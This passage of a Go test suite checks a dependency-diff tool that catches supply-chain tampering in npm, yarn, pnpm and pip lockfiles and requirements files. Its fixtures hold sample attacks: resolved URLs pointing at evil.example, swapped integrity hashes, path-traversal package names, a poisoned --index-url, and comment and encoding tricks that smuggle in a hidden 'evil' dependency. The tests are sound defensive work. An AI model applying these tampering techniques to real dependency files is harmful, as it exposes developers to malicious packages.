package depdiff

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func extractChanges(changes []FileChange) Result {
	return ExtractChangesWithOptions(changes, ExtractOptions{})
}

func extractGit(ctx context.Context, repoDir string, baseRef string, headRef string) (Result, error) {
	return ExtractGitWithOptions(ctx, repoDir, baseRef, headRef, ExtractOptions{})
}

func TestExtractChangesNPMHardening(t *testing.T) {
	t.Parallel()

	t.Run("exact package.json pin without lockfile succeeds", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:        "package.json",
			Status:      "M",
			BaseContent: []byte(`{"dependencies":{"left-pad":"1.0.0"}}`),
			HeadContent: []byte(`{"dependencies":{"left-pad":"1.1.0"}}`),
		}})
		if len(res.Issues) != 0 || len(res.Upgrades) != 1 {
			t.Fatalf("res = %#v, want 1 upgrade and 0 issues", res)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
	})

	t.Run("range spec without lockfile requires review (H4)", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:        "package.json",
			Status:      "M",
			BaseContent: []byte(`{"dependencies":{"left-pad":"^1.0.0"}}`),
			HeadContent: []byte(`{"dependencies":{"left-pad":"^1.1.0"}}`),
		}})
		if len(res.Upgrades) != 0 || len(res.Issues) != 1 {
			t.Fatalf("res = %#v, want 0 upgrades and 1 range issue", res)
		}
	})

	t.Run("range spec with verified package-lock.json succeeds cleanly", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"left-pad":"^1.0.0"}}`),
				HeadContent: []byte(`{"dependencies":{"left-pad":"^1.1.0"}}`),
			},
			{
				Path:   "package-lock.json",
				Status: "M",
				BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "app", "version": "1.0.0"},
    "node_modules/left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-aaa"
    }
  }
}`),
				HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "app", "version": "1.0.0"},
    "node_modules/left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-bbb"
    }
  }
}`),
			},
		})
		if len(res.Issues) != 0 || len(res.Upgrades) != 1 {
			t.Fatalf("res = %#v, want 1 upgrade and 0 issues", res)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
	})

	t.Run("C1 PoC: swapped resolved tarball URL on version bump is flagged", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"lodash":"^4.17.20"}}`),
				HeadContent: []byte(`{"dependencies":{"lodash":"^4.17.21"}}`),
			},
			{
				Path:   "package-lock.json",
				Status: "M",
				BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.20",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz",
      "integrity": "sha512-old"
    }
  }
}`),
				HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://evil.example/lodash.tgz",
      "integrity": "sha512-evil"
    }
  }
}`),
			},
		})
		if len(res.Issues) == 0 {
			t.Fatalf("expected issue for evil resolved URL, got %#v", res)
		}
		assertIssueContains(t, res.Issues, "evil.example")
	})

	t.Run("C1: same-host package substitution in resolved URL is flagged", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.20",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz",
      "integrity": "sha512-old"
    }
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://registry.npmjs.org/evil-pkg/-/evil-pkg-1.0.0.tgz",
      "integrity": "sha512-evil"
    }
  }
}`),
		}})
		assertIssueContains(t, res.Issues, "non-default or mismatched resolved URL")
	})

	t.Run("C1: swapped integrity with unchanged version is flagged", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
      "integrity": "sha512-good"
    }
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
      "integrity": "sha512-tampered"
    }
  }
}`),
		}})
		if len(res.Upgrades) != 0 {
			t.Fatalf("upgrades = %#v, want none", res.Upgrades)
		}
		assertIssueContains(t, res.Issues, "changed source or integrity without changing version")
	})

	t.Run("C2a & C2b PoC: paired lockfile still catches evil transitive swap and hidden addition", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"left-pad":"^1.0.0"}}`),
				HeadContent: []byte(`{"dependencies":{"left-pad":"^1.1.0"}}`),
			},
			{
				Path:   "package-lock.json",
				Status: "M",
				BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    },
    "node_modules/debug": {
      "version": "4.3.4",
      "resolved": "https://registry.npmjs.org/debug/-/debug-4.3.4.tgz",
      "integrity": "sha512-d"
    }
  }
}`),
				HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    },
    "node_modules/debug": {
      "version": "4.3.4",
      "resolved": "https://evil.example/debug.tgz",
      "integrity": "sha512-evil"
    },
    "node_modules/evil-added": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/evil-added/-/evil-added-1.0.0.tgz",
      "integrity": "sha512-e"
    }
  }
}`),
			},
		})
		if len(res.Upgrades) != 1 {
			t.Fatalf("upgrades = %#v, want 1 (left-pad)", res.Upgrades)
		}
		assertIssueContains(t, res.Issues, "evil.example")
		assertIssueContains(t, res.Issues, "evil-added")
	})

	t.Run("C2e: nested node_modules tampering and v1 nested dependencies are caught", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/ms": {
      "version": "2.1.2",
      "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.2.tgz",
      "integrity": "sha512-root"
    },
    "node_modules/a/node_modules/ms": {
      "version": "2.0.0",
      "resolved": "https://registry.npmjs.org/ms/-/ms-2.0.0.tgz",
      "integrity": "sha512-nested"
    }
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/ms": {
      "version": "2.1.2",
      "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.2.tgz",
      "integrity": "sha512-root"
    },
    "node_modules/a/node_modules/ms": {
      "version": "2.0.0",
      "resolved": "https://evil.example/ms.tgz",
      "integrity": "sha512-evil"
    }
  }
}`),
		}})
		assertIssueContains(t, res.Issues, "evil.example")

		resV1 := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 1,
  "dependencies": {
    "a": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",
      "integrity": "sha512-a",
      "dependencies": {
        "ms": {
          "version": "2.0.0",
          "resolved": "https://registry.npmjs.org/ms/-/ms-2.0.0.tgz",
          "integrity": "sha512-ms1"
        }
      }
    }
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 1,
  "dependencies": {
    "a": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",
      "integrity": "sha512-a",
      "dependencies": {
        "ms": {
          "version": "2.1.2",
          "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.2.tgz",
          "integrity": "sha512-ms2"
        }
      }
    }
  }
}`),
		}})
		if len(resV1.Issues) != 0 || len(resV1.Upgrades) != 1 {
			t.Fatalf("resV1 = %#v, want 1 nested ms upgrade and 0 issues", resV1)
		}
		assertUpgrade(t, resV1.Upgrades[0], "npm", "ms", "2.0.0", "2.1.2")
	})

	t.Run("hoisting unchanged package to new location does not produce false issue", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/a/node_modules/ms": {
      "version": "2.1.2",
      "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.2.tgz",
      "integrity": "sha512-ms"
    },
    "node_modules/left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    }
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/ms": {
      "version": "2.1.2",
      "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.2.tgz",
      "integrity": "sha512-ms"
    },
    "node_modules/left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    }
  }
}`),
		}})
		if len(res.Issues) != 0 || len(res.Upgrades) != 1 {
			t.Fatalf("res = %#v, want hoisted ms ignored and 1 left-pad upgrade", res)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
	})

	t.Run("H5: multiple lockfiles in same directory are both diffed", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{
			{
				Path:        "package-lock.json",
				Status:      "M",
				BaseContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.0.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz","integrity":"sha512-1"}}}`),
				HeadContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.1.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz","integrity":"sha512-2"}}}`),
			},
			{
				Path:   "yarn.lock",
				Status: "M",
				BaseContent: []byte(`left-pad@^1.0.0:
  version "1.0.0"
  resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.0.0.tgz#aaa"
`),
				HeadContent: []byte(`left-pad@^1.1.0:
  version "1.1.0"
  resolved "https://evil.example/left-pad.tgz#bbb"
`),
			},
		})
		assertIssueContains(t, res.Issues, "evil.example")
	})

	t.Run("B6: yarn classic registry.yarnpkg.com + #sha1 and yarn berry builtin compat patch + cacheKey", func(t *testing.T) {
		t.Parallel()

		resClassic := extractChanges([]FileChange{{
			Path:   "yarn.lock",
			Status: "M",
			BaseContent: []byte(`# yarn lockfile v1

"@scope/pkg@^1.0.0":
  version "1.0.0"
  resolved "https://registry.yarnpkg.com/@scope/pkg/-/pkg-1.0.0.tgz#111111"
`),
			HeadContent: []byte(`# yarn lockfile v1

"@scope/pkg@^1.1.0":
  version "1.1.0"
  resolved "https://registry.yarnpkg.com/@scope/pkg/-/pkg-1.1.0.tgz#222222"
`),
		}})
		if len(resClassic.Issues) != 0 || len(resClassic.Upgrades) != 1 {
			t.Fatalf("resClassic = %#v, want 1 upgrade and 0 issues", resClassic)
		}
		assertUpgrade(t, resClassic.Upgrades[0], "npm", "@scope/pkg", "1.0.0", "1.1.0")

		// Yarn Berry 4 real dual-block layout (plain npm: + optional!builtin<compat/typescript>)
		// and Yarn 3 (~builtin<compat/typescript>) must both upgrade cleanly with 0 issues (B6).
		resBerryOK := extractChanges([]FileChange{{
			Path:   "yarn.lock",
			Status: "M",
			BaseContent: []byte(`__metadata:
  version: 8
  cacheKey: 10c0

"typescript@npm:5.3.3":
  version: 5.3.3
  resolution: "typescript@npm:5.3.3"
  checksum: 10c0/plain-old

"typescript@npm:^5.3.0":
  version: 5.3.3
  resolution: "typescript@patch:typescript@npm%3A5.3.3#optional!builtin<compat/typescript>::version=5.3.3&hash=aaa"
  checksum: 10c0/patch-old

"resolve@npm:^1.22.0":
  version: 1.22.4
  resolution: "resolve@patch:resolve@npm%3A1.22.4#~builtin<compat/resolve>"
  checksum: 10c0/y3-old
`),
			HeadContent: []byte(`__metadata:
  version: 8
  cacheKey: 10c0

"typescript@npm:5.4.5":
  version: 5.4.5
  resolution: "typescript@npm:5.4.5"
  checksum: 10c0/plain-new

"typescript@npm:^5.4.0":
  version: 5.4.5
  resolution: "typescript@patch:typescript@npm%3A5.4.5#optional!builtin<compat/typescript>::version=5.4.5&hash=bbb"
  checksum: 10c0/patch-new

"resolve@npm:^1.22.0":
  version: 1.22.8
  resolution: "resolve@patch:resolve@npm%3A1.22.8#~builtin<compat/resolve>"
  checksum: 10c0/y3-new
`),
		}})
		if len(resBerryOK.Issues) != 0 || len(resBerryOK.Upgrades) != 2 {
			t.Fatalf("resBerryOK = %#v, want 2 upgrades (resolve + typescript) and 0 issues", resBerryOK)
		}
		assertUpgrade(t, resBerryOK.Upgrades[0], "npm", "resolve", "1.22.4", "1.22.8")
		assertUpgrade(t, resBerryOK.Upgrades[1], "npm", "typescript", "5.3.3", "5.4.5")

		resBerryUserPatch := extractChanges([]FileChange{{
			Path:   "yarn.lock",
			Status: "M",
			BaseContent: []byte(`__metadata:
  version: 8
  cacheKey: 10c0

"lodash@npm:^4.17.20":
  version: 4.17.21
  resolution: "lodash@npm:4.17.21"
  checksum: 10c0/aaa
`),
			HeadContent: []byte(`__metadata:
  version: 8
  cacheKey: 10c0

"lodash@npm:^4.17.20":
  version: 4.17.21
  resolution: "lodash@patch:lodash@npm%3A4.17.21#~/.yarn/patches/lodash.patch"
  checksum: 10c0/bbb
`),
		}})
		assertIssueContains(t, resBerryUserPatch.Issues, "non-builtin yarn patch")

		// Yarn Berry cacheKey change emits ONE metadata issue, not N checksum issues.
		resCacheKey := extractChanges([]FileChange{{
			Path:   "yarn.lock",
			Status: "M",
			BaseContent: []byte(`__metadata:
  version: 8
  cacheKey: 10c0

"a@npm:1.0.0":
  version: 1.0.0
  resolution: "a@npm:1.0.0"
  checksum: 10c0/aaa

"b@npm:2.0.0":
  version: 2.0.0
  resolution: "b@npm:2.0.0"
  checksum: 10c0/bbb
`),
			HeadContent: []byte(`__metadata:
  version: 8
  cacheKey: 10c1

"a@npm:1.0.0":
  version: 1.0.0
  resolution: "a@npm:1.0.0"
  checksum: 10c1/aaa

"b@npm:2.0.0":
  version: 2.0.0
  resolution: "b@npm:2.0.0"
  checksum: 10c1/bbb
`),
		}})
		if len(resCacheKey.Issues) != 1 {
			t.Fatalf("resCacheKey.Issues = %#v, want exactly 1 cacheKey issue", resCacheKey.Issues)
		}
		assertIssueContains(t, resCacheKey.Issues, "cacheKey")
	})

	t.Run("M3: pnpm v5 peer suffixes and scoped/underscore names parsed accurately", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "pnpm-lock.yaml",
			Status: "M",
			BaseContent: []byte(`lockfileVersion: 5.4
packages:
  /react-dom/18.2.0_react@18.3.1:
    resolution: {integrity: sha512-old}
  /@babel/core/7.24.0_@types+node@20:
    resolution: {integrity: sha512-b1}
  /my_pkg/1.0.0_peer@2.0.0:
    resolution: {integrity: sha512-m1}
`),
			HeadContent: []byte(`lockfileVersion: 5.4
packages:
  /react-dom/18.3.1_react@18.3.1:
    resolution: {integrity: sha512-new}
  /@babel/core/7.24.1_@types+node@20:
    resolution: {integrity: sha512-b2}
  /my_pkg/1.0.0_peer@2.0.0:
    resolution: {integrity: sha512-m1}
`),
		}})
		if len(res.Issues) != 0 || len(res.Upgrades) != 2 {
			t.Fatalf("res = %#v, want 2 clean upgrades and 0 issues", res)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "@babel/core", "7.24.0", "7.24.1")
		assertUpgrade(t, res.Upgrades[1], "npm", "react-dom", "18.2.0", "18.3.1")
	})

	t.Run("H3 & B6: package.json overrides/packageManager/aliases and workspace target changes", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "package.json",
			Status: "M",
			BaseContent: []byte(`{
  "packageManager": "pnpm@9.0.0",
  "dependencies": {"left-pad": "1.0.0"}
}`),
			HeadContent: []byte(`{
  "packageManager": "pnpm@9.1.0",
  "overrides": {"lodash": "4.17.21"},
  "dependenciesMeta": {"left-pad@1.1.0": {"unplugged": true}},
  "dependencies": {"left-pad": "1.1.0"}
}`),
		}})
		assertIssueContains(t, res.Issues, `"overrides"`)
		assertIssueContains(t, res.Issues, `"dependenciesMeta"`)
		assertIssueContains(t, res.Issues, `"packageManager"`)

		// Workspace version bump with same target allowed; changing target flagged.
		resWS := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "packages/web": {"name": "@repo/web", "version": "1.0.0"},
    "node_modules/@repo/web": {"resolved": "packages/web", "link": true},
    "node_modules/left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    }
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "packages/web": {"name": "@repo/web", "version": "1.0.1"},
    "node_modules/@repo/web": {"resolved": "packages/web", "link": true},
    "node_modules/left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    }
  }
}`),
		}})
		if len(resWS.Issues) != 0 || len(resWS.Upgrades) != 1 {
			t.Fatalf("resWS = %#v, want workspace bump allowed and 1 left-pad upgrade", resWS)
		}

		resWSTargetChange := extractChanges([]FileChange{{
			Path:   "package-lock.json",
			Status: "M",
			BaseContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/@repo/web": {"resolved": "packages/web", "link": true}
  }
}`),
			HeadContent: []byte(`{
  "lockfileVersion": 3,
  "packages": {
    "node_modules/@repo/web": {"resolved": "packages/evil", "link": true}
  }
}`),
		}})
		assertIssueContains(t, resWSTargetChange.Issues, "changed target")
	})

	t.Run("M1 & M4 & B7: downgrade flagged, invalid lockfile package name rejected, whole lockfile add/delete emits 1 issue", func(t *testing.T) {
		t.Parallel()

		// Manifest exact downgrade is flagged even when lockfile baseline was lower.
		resManifestDown := extractChanges([]FileChange{
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"left-pad":"2.0.0"}}`),
				HeadContent: []byte(`{"dependencies":{"left-pad":"1.5.0"}}`),
			},
			{
				Path:        "package-lock.json",
				Status:      "M",
				BaseContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.0.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz","integrity":"sha512-1"}}}`),
				HeadContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.5.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.5.0.tgz","integrity":"sha512-2"}}}`),
			},
		})
		assertIssueContains(t, resManifestDown.Issues, "downgraded from 2.0.0 to 1.5.0")

		// Manifest range ^1.0.0 -> ^3.0.0 is NOT satisfied by lockfile candidate 2.0.0.
		resRangeMismatch := extractChanges([]FileChange{
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"left-pad":"^1.0.0"}}`),
				HeadContent: []byte(`{"dependencies":{"left-pad":"^3.0.0"}}`),
			},
			{
				Path:        "package-lock.json",
				Status:      "M",
				BaseContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.0.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz","integrity":"sha512-1"}}}`),
				HeadContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"2.0.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-2.0.0.tgz","integrity":"sha512-2"}}}`),
			},
		})
		assertIssueContains(t, resRangeMismatch.Issues, "not an exact pin")

		resDown := extractChanges([]FileChange{{
			Path:        "package.json",
			Status:      "M",
			BaseContent: []byte(`{"dependencies":{"left-pad":"1.2.0"}}`),
			HeadContent: []byte(`{"dependencies":{"left-pad":"1.1.0"}}`),
		}})
		if len(resDown.Upgrades) != 1 {
			t.Fatalf("upgrades = %#v, want 1 (still evaluated)", resDown.Upgrades)
		}
		assertIssueContains(t, resDown.Issues, "downgraded")

		resBadName := extractChanges([]FileChange{{
			Path:        "package-lock.json",
			Status:      "M",
			BaseContent: []byte(`{"lockfileVersion":3,"packages":{}}`),
			HeadContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/../../evil":{"name":"../../evil","version":"1.0.0","resolved":"https://registry.npmjs.org/../../evil/-/evil-1.0.0.tgz"}}}`),
		}})
		assertIssueContains(t, resBadName.Issues, "invalid npm package name")

		resAddLock := extractChanges([]FileChange{{
			Path:        "package-lock.json",
			Status:      "A",
			HeadContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/a":{"version":"1.0.0"},"node_modules/b":{"version":"2.0.0"}}}`),
		}})
		if len(resAddLock.Issues) != 1 {
			t.Fatalf("resAddLock.Issues = %#v, want 1 whole-lockfile issue", resAddLock.Issues)
		}

		resDelLock := extractChanges([]FileChange{{
			Path:        "package-lock.json",
			Status:      "D",
			BaseContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/a":{"version":"1.0.0"}}}`),
		}})
		if len(resDelLock.Issues) != 1 {
			t.Fatalf("resDelLock.Issues = %#v, want 1 whole-lockfile deleted issue", resDelLock.Issues)
		}
	})
}

func TestExtractChangesPIPHardening(t *testing.T) {
	t.Parallel()

	t.Run("requirements.txt exact pins, hashes, multi-markers, and -r/-c allowlist", func(t *testing.T) {
		t.Parallel()

		// Clean exact pin bump with matching --hash update.
		res := extractChanges([]FileChange{{
			Path:   "requirements/prod.txt",
			Status: "M",
			BaseContent: []byte(`requests==2.31.0 \
    --hash=sha256:aaa
urllib3==1.26.18 ; python_version < "3.10"
urllib3==2.2.1 ; python_version >= "3.10"
`),
			HeadContent: []byte(`requests==2.32.0 \
    --hash=sha256:bbb
urllib3==1.26.19 ; python_version < "3.10"
urllib3==2.2.1 ; python_version >= "3.10"
`),
		}})
		if len(res.Issues) != 0 || len(res.Upgrades) != 2 {
			t.Fatalf("res = %#v, want 2 upgrades (requests + urllib3) and 0 issues", res)
		}
		assertUpgrade(t, res.Upgrades[0], "pip", "requests", "2.31.0", "2.32.0")
		assertUpgrade(t, res.Upgrades[1], "pip", "urllib3", "1.26.18", "1.26.19")

		// Same version with changed --hash is flagged.
		resHash := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("six==1.16.0 --hash=sha256:aaa\n"),
			HeadContent: []byte("six==1.16.0 --hash=sha256:bbb\n"),
		}})
		assertIssueContains(t, resHash.Issues, "changed --hash values")

		// Changing extras (e.g. requests -> requests[socks]) is flagged.
		resExtras := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("requests==2.32.0\n"),
			HeadContent: []byte("requests[socks]==2.32.0\n"),
		}})
		assertIssueContains(t, resExtras.Issues, "changed extras")

		// Added -r / --no-binary / --config-settings line is flagged via allowlist (H3 + Medium).
		resOpt := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("six==1.16.0\n"),
			HeadContent: []byte("-r evil.txt\nsix==1.17.0\n"),
		}})
		assertIssueContains(t, resOpt.Issues, "pip option or include line changed")

		// Range >= without lockfile is flagged (H4).
		resRange := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("requests>=2.31.0\n"),
			HeadContent: []byte("requests>=2.32.0\n"),
		}})
		if len(resRange.Upgrades) != 0 {
			t.Fatalf("upgrades = %#v, want none for range without lockfile", resRange.Upgrades)
		}
		assertIssueContains(t, resRange.Issues, "not an exact pin")

		// Comment line ending with '\' must NOT swallow the following requirement line.
		resCommentCont := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("requests==2.31.0\n"),
			HeadContent: []byte("requests==2.32.0\n# note \\\nevil==6.6.6\n"),
		}})
		assertIssueContains(t, resCommentCont.Issues, "added pip dependency evil")

		// Full-line comment interrupts an active continuation so a following line is never swallowed.
		resInterruptedCont := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("requests==2.31.0\n"),
			HeadContent: []byte("requests==2.32.0 \\\n# note \\\nevil==6.6.6\n"),
		}})
		assertIssueContains(t, resInterruptedCont.Issues, "added pip dependency evil")

		// Non-LF Python splitlines() separators inside comments must split lines.
		for _, sep := range []string{"\f", "\u2028", "\u2029", "\r", "\v", "\x1c", "\x1d", "\x1e", "\u0085"} {
			resSep := extractChanges([]FileChange{{
				Path:        "requirements.txt",
				Status:      "M",
				BaseContent: []byte("requests==2.31.0\n"),
				HeadContent: []byte("requests==2.32.0\n# note" + sep + "evil==6.6.6\n"),
			}})
			assertIssueContains(t, resSep.Issues, "added pip dependency evil")
		}

		// Reordering pip option lines (e.g. --index-url, --no-binary/--only-binary) must be flagged.
		resDashOrder := extractChanges([]FileChange{{
			Path:   "requirements.txt",
			Status: "M",
			BaseContent: []byte("--index-url https://evil.example/simple\n" +
				"--index-url https://pypi.org/simple\n" +
				"requests==2.31.0\n"),
			HeadContent: []byte("--index-url https://pypi.org/simple\n" +
				"--index-url https://evil.example/simple\n" +
				"requests==2.32.0\n"),
		}})
		assertIssueContains(t, resDashOrder.Issues, "pip option or include line changed")

		// Backslash followed by trailing spaces is NOT a continuation in pip.
		resTrailingSpaceSlash := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("requests==2.31.0\n"),
			HeadContent: []byte("requests==2.32.0 \\   \nevil==6.6.6\n"),
		}})
		assertIssueContains(t, resTrailingSpaceSlash.Issues, "added pip dependency evil")

		// UTF-8 BOM must be stripped before comment detection so a BOM-prefixed comment
		// ending with '\' cannot swallow the following line.
		resUTF8BOM := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("\xef\xbb\xbf# deps\nrequests==2.31.0\n"),
			HeadContent: []byte("\xef\xbb\xbf# deps #\\\nevil==6.6.6\nrequests==2.32.0\n"),
		}})
		assertIssueContains(t, resUTF8BOM.Issues, "added pip dependency evil")

		// Non-UTF-8 BOM (UTF-16/UTF-32), PEP 263 non-UTF-8 coding declarations (latin-1, utf-7),
		// and invalid UTF-8 bytes must fail closed with a parse issue.
		for _, tc := range []struct {
			name string
			head []byte
			want string
		}{
			{
				name: "utf-16 LE BOM",
				head: []byte{0xff, 0xfe, 'r', 0x00},
				want: "non-UTF-8 BOM",
			},
			{
				name: "utf-32 BE BOM",
				head: []byte{0x00, 0x00, 0xfe, 0xff, 0x00, 0x00, 0x00, 'r'},
				want: "non-UTF-8 BOM",
			},
			{
				name: "latin-1 coding comment with C3 85",
				head: []byte("# -*- coding: latin-1 -*-\nrequests==2.32.0\n# note \xc3\x85evil==6.6.6\n"),
				want: "non-UTF-8 encoding declaration",
			},
			{
				name: "utf-7 coding comment",
				head: []byte("# coding: utf-7\nrequests==2.32.0\n# note+AAo-evil==6.6.6\n"),
				want: "non-UTF-8 encoding declaration",
			},
			{
				name: "invalid UTF-8 raw 0x85 byte",
				head: []byte("requests==2.32.0\n# note \x85evil==6.6.6\n"),
				want: "invalid UTF-8 bytes",
			},
		} {
			resEnc := extractChanges([]FileChange{{
				Path:        "requirements.txt",
				Status:      "M",
				BaseContent: []byte("requests==2.31.0\n"),
				HeadContent: tc.head,
			}})
			if len(resEnc.Upgrades) != 0 {
				t.Fatalf("%s: upgrades = %#v, want none on encoding error", tc.name, resEnc.Upgrades)
			}
			assertIssueContains(t, resEnc.Issues, tc.want)
		}

		// Valid UTF-8 coding comment (e.g. # -*- coding: utf-8 -*-) remains allowed.
		resUTF8Coding := extractChanges([]FileChange{{
			Path:        "requirements.txt",
			Status:      "M",
			BaseContent: []byte("# -*- coding: utf-8 -*-\nrequests==2.31.0\n"),
			HeadContent: []byte("# -*- coding: utf-8 -*-\nrequests==2.32.0\n"),
		}})
		if len(resUTF8Coding.Issues) != 0 || len(resUTF8Coding.Upgrades) != 1 {
			t.Fatalf("resUTF8Coding = %#v, want 1 clean upgrade and 0 issues", resUTF8Coding)
		}
	})

	t.Run("C1 & H3: uv.lock custom registry/wheel URL and pyproject [tool.uv]/[build-system]", func(t *testing.T) {
		t.Parallel()

		// Clean pyproject range + uv.lock PyPI transition + unchanged editable member bump.
		resOK := extractChanges([]FileChange{
			{
				Path:        "pyproject.toml",
				Status:      "M",
				BaseContent: []byte("[project]\ndependencies = [\"httpx>=0.27.0\"]\n"),
				HeadContent: []byte("[project]\ndependencies = [\"httpx>=0.28.0\"]\n"),
